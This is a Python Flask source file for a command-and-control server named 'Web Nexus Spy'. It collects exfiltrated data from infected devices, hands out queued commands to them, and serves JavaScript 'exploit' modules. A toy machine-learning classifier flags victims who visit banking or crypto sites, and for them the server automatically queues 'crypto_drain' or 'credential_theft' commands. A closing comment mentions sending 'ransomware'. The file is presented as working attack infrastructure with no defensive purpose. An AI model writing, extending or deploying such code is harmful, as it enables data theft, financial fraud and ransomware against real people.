from flask import Flask, request, jsonify
from sklearn.linear_model import LogisticRegression  # Simple ML for AI targeting
import random

app = Flask(__name__)
exfil_data = {}  # Device ID -> Stolen data
commands = {}    # Device ID -> Command queue
model = LogisticRegression()  # Trained on dummy data for "rich" profiling

# Dummy training (adapt with real data: e.g., URLs with high-balance indicators)
X_train = [[1 if 'bank' in url else 0] for url in ['bank.com', 'crypto.com', 'poor.site']]  # Features
y_train = [1, 1, 0]  # 1 = rich target
model.fit(X_train, y_train)

@app.route('/')
def dashboard():
    """Root route showing C2 server dashboard"""
    html = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Web Nexus Spy - C2 Server Dashboard</title>
        <style>
            body {{ font-family: Arial, sans-serif; margin: 20px; background: #1a1a1a; color: #00ff00; }}
            .container {{ max-width: 1200px; margin: 0 auto; }}
            .header {{ text-align: center; border-bottom: 2px solid #00ff00; padding-bottom: 20px; margin-bottom: 30px; }}
            .status {{ background: #2a2a2a; padding: 20px; border-radius: 10px; margin-bottom: 20px; }}
            .endpoints {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(300px, 1fr)); gap: 20px; }}
            .endpoint {{ background: #2a2a2a; padding: 20px; border-radius: 10px; border-left: 4px solid #00ff00; }}
            .endpoint h3 {{ margin-top: 0; color: #00ff00; }}
            .stats {{ background: #2a2a2a; padding: 20px; border-radius: 10px; margin-bottom: 20px; }}
            .stat-item {{ display: flex; justify-content: space-between; margin-bottom: 10px; }}
            code {{ background: #333; padding: 2px 6px; border-radius: 3px; }}
        </style>
    </head>
    <body>
        <div class="container">
            <div class="header">
                <h1>🕵️ Web Nexus Spy - C2 Server</h1>
                <p>Command & Control Server Dashboard</p>
            </div>
            
            <div class="status">
                <h2>🟢 Server Status: ONLINE</h2>
                <p>Server is running and listening for connections</p>
            </div>
            
            <div class="stats">
                <h2>📊 Server Statistics</h2>
                <div class="stat-item">
                    <span>Active Devices:</span>
                    <span>{len(commands)}</span>
                </div>
                <div class="stat-item">
                    <span>Total Exfil Data:</span>
                    <span>{sum(len(data) for data in exfil_data.values())}</span>
                </div>
                <div class="stat-item">
                    <span>Pending Commands:</span>
                    <span>{sum(len(cmd_list) for cmd_list in commands.values())}</span>
                </div>
            </div>
            
            <div class="endpoints">
                <div class="endpoint">
                    <h3>📡 Commands Endpoint</h3>
                    <p><code>GET /commands?id=DEVICE_ID</code></p>
                    <p>Retrieve commands for a specific device</p>
                    <p><strong>Response:</strong> Command string or 'idle'</p>
                </div>
                
                <div class="endpoint">
                    <h3>📤 Exfil Endpoint</h3>
                    <p><code>POST /exfil</code></p>
                    <p>Receive exfiltrated data from devices</p>
                    <p><strong>Body:</strong> JSON with device ID and data</p>
                </div>
                
                <div class="endpoint">
                    <h3>🎯 Profile Endpoint</h3>
                    <p><code>POST /profile</code></p>
                    <p>Profile targets using ML for targeting</p>
                    <p><strong>Features:</strong> AI-powered rich target detection</p>
                </div>
                
                <div class="endpoint">
                    <h3>🔧 Module Endpoint</h3>
                    <p><code>GET /module?cmd={command}</code></p>
                    <p>Dynamic module loading for exploits</p>
                    <p><strong>Response:</strong> JavaScript code or empty module</p>
                </div>
            </div>
            
            <div style="text-align: center; margin-top: 30px; padding: 20px; background: #2a2a2a; border-radius: 10px;">
                <p><strong>Server running on port 8080</strong></p>
                <p>Ready to receive connections from Web Nexus Spy clients</p>
            </div>
        </div>
    </body>
    </html>
    """
    return html

@app.route('/commands')
def get_command():
    device_id = request.args.get('id')
    if device_id in commands and commands[device_id]:
        return commands[device_id].pop(0)
    return 'idle'

@app.route('/exfil', methods=['POST'])
def exfil():
    data = request.json
    device_id = data.get('id', 'unknown')
    exfil_data.setdefault(device_id, []).append(data)
    print(f"[Exfil] From {device_id}: {data}")
    return 'OK'

@app.route('/profile', methods=['POST'])
def profile():
    data = request.json
    url_feature = [1 if 'bank' in data['url'] or 'crypto' in data['url'] else 0]
    is_rich = model.predict([url_feature])[0]
    if is_rich:
        send_command(data['id'], random.choice(['crypto_drain', 'credential_theft']))  # Auto-target rich
    return 'OK'

@app.route('/module')
def get_module():
    cmd = request.args.get('cmd')
    # Dynamic module example (add more)
    if cmd == 'new_exploit':
        return 'alert("New exploit loaded!"); // Add real JS here'
    return '// Empty module'

def send_command(device_id, cmd):
    if device_id not in commands:
        commands[device_id] = []
    commands[device_id].append(cmd)
    print(f"[C2] Sent '{cmd}' to {device_id}")

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)
    # Example: send_command('target123', 'ransomware')  # From console or API
    